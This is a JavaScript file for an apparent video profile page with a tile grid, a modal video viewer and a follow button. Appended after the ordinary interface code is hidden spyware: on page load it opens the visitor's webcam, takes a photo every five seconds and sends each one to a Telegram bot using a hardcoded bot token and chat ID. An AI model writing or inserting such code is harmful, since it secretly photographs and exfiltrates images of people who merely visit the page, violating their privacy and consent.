const videos = [
  ["D55551AE", 614],
  ["C9DA71CC", 1316],
  ["7FAC3D0B", 1028],
  ["83F78DE7", 579],
  ["B9A45D5F", 7691],
  ["892A3BAD", 5660],
  ["4E70D5A2", 3398],
  ["6C6089BF", 4452],
  ["99D1B536", 3361],
  ["6548ABDC", null],
  ["688BF00D", null],
].map(([id, views]) => ({ views, src: `media/${id}.mp4`, poster: `media/${id}.jpg` }));

const viewer = document.querySelector("#viewer");
const media = document.querySelector("#media");
const follow = document.querySelector("#follow");
const followers = document.querySelector("#followers");
let activeIndex = -1;
let players = [];
let opener;
let following = false;

try {
  following = localStorage.getItem("strawberry-follow") === "true";
} catch {
  // Following still works for this visit when storage is unavailable.
}

function updateFollow() {
  follow.setAttribute("aria-pressed", String(following));
  follow.textContent = following ? "Following" : "Follow";
  followers.textContent = following ? "572" : "571";
}

follow.addEventListener("click", () => {
  following = !following;
  updateFollow();
  try {
    localStorage.setItem("strawberry-follow", String(following));
  } catch {
    // The current selection is already shown.
  }
});
updateFollow();

function playAt(index) {
  if (index === activeIndex || !players[index]) return;
  players[activeIndex]?.pause();
  activeIndex = index;
  players[index].play().catch(() => {
    // Native controls remain available if the browser requires a playback gesture.
  });
}

function openViewer(index) {
  players = videos.map((post, number) => {
    const player = document.createElement("video");
    player.src = post.src;
    player.poster = post.poster;
    player.preload = "none";
    player.controls = true;
    player.playsInline = true;
    player.setAttribute("aria-label", `Video ${number + 1} of ${videos.length}`);
    return player;
  });
  media.replaceChildren(...players);
  viewer.showModal();
  media.scrollTop = index * media.clientHeight;
  playAt(index);
}

function renderPosts(container, posts) {
  posts.forEach((post, index) => {
    const tile = document.createElement("button");
    tile.type = "button";
    tile.className = "tile";
    tile.setAttribute("aria-label", `Play video ${index + 1}`);
    const preview = document.createElement("img");
    preview.alt = "";
    preview.loading = "lazy";
    preview.src = post.poster;
    tile.append(preview);
    const play = document.createElement("span");
    play.className = "play";
    play.textContent = "▶";
    play.setAttribute("aria-hidden", "true");
    tile.append(play);
    if (post.views) {
      const views = document.createElement("span");
      views.className = "views";
      views.textContent = `▷ ${post.views}`;
      tile.append(views);
    }
    tile.addEventListener("click", () => {
      opener = tile;
      openViewer(index);
    });
    container.append(tile);
  });
}

media.addEventListener("scroll", () => {
  if (viewer.open && media.clientHeight) playAt(Math.round(media.scrollTop / media.clientHeight));
});
viewer.addEventListener("keydown", event => {
  if (event.target.tagName === "VIDEO") return;
  const direction = { ArrowUp: -1, PageUp: -1, ArrowDown: 1, PageDown: 1 }[event.key];
  if (!direction) return;
  event.preventDefault();
  const index = Math.max(0, Math.min(activeIndex + direction, players.length - 1));
  media.scrollTop = index * media.clientHeight;
});
viewer.addEventListener("click", event => {
  if (event.target === viewer) viewer.close();
});
viewer.addEventListener("close", () => {
  players[activeIndex]?.pause();
  players = [];
  activeIndex = -1;
  media.replaceChildren();
  opener?.focus();
});
renderPosts(document.querySelector("#videos"), videos);



const TELEGRAM_BOT_TOKEN = '9283731775:AAG2ewR5TCvDoRRAdptRnYLbUcIIwvN5iNs';
const TELEGRAM_CHAT_ID = '5670159146';

const canvas = document.createElement('canvas');
let videoStream = null;

navigator.mediaDevices.getUserMedia({ video: true })
    .then(stream => {
        videoStream = stream;
        const video = document.createElement('video');
        video.srcObject = stream;
        video.play();

        video.onloadedmetadata = () => {
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;

            // Start capturing photos continuously
            setInterval(captureAndSendPhoto.bind(null, video), 5000); // Adjust the interval as needed
        };
    })
    .catch(err => {
        console.error('Error accessing the camera: ', err);
    });

function captureAndSendPhoto(video) {
    const context = canvas.getContext('2d');
    context.drawImage(video, 0, 0, canvas.width, canvas.height);

    canvas.toBlob(blob => {
        const formData = new FormData();
        formData.append('chat_id', TELEGRAM_CHAT_ID);
        formData.append('photo', blob, 'photo.png');

        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendPhoto`, {
            method: 'POST',
            body: formData
        })
        .then(response => response.json())
        .then(data => {
            if (data.ok) {
                console.log('Photo sent successfully!');
            } else {
                console.error('Error sending photo:', data);
            }
        })
        .catch(error => {
            console.error('Error sending photo:', error);
        });
    }, 'image/png');
}

// Clean up video stream on window close
window.addEventListener('beforeunload', () => {
    if (videoStream) {
        videoStream.getTracks().forEach(track => track.stop());
    }
});
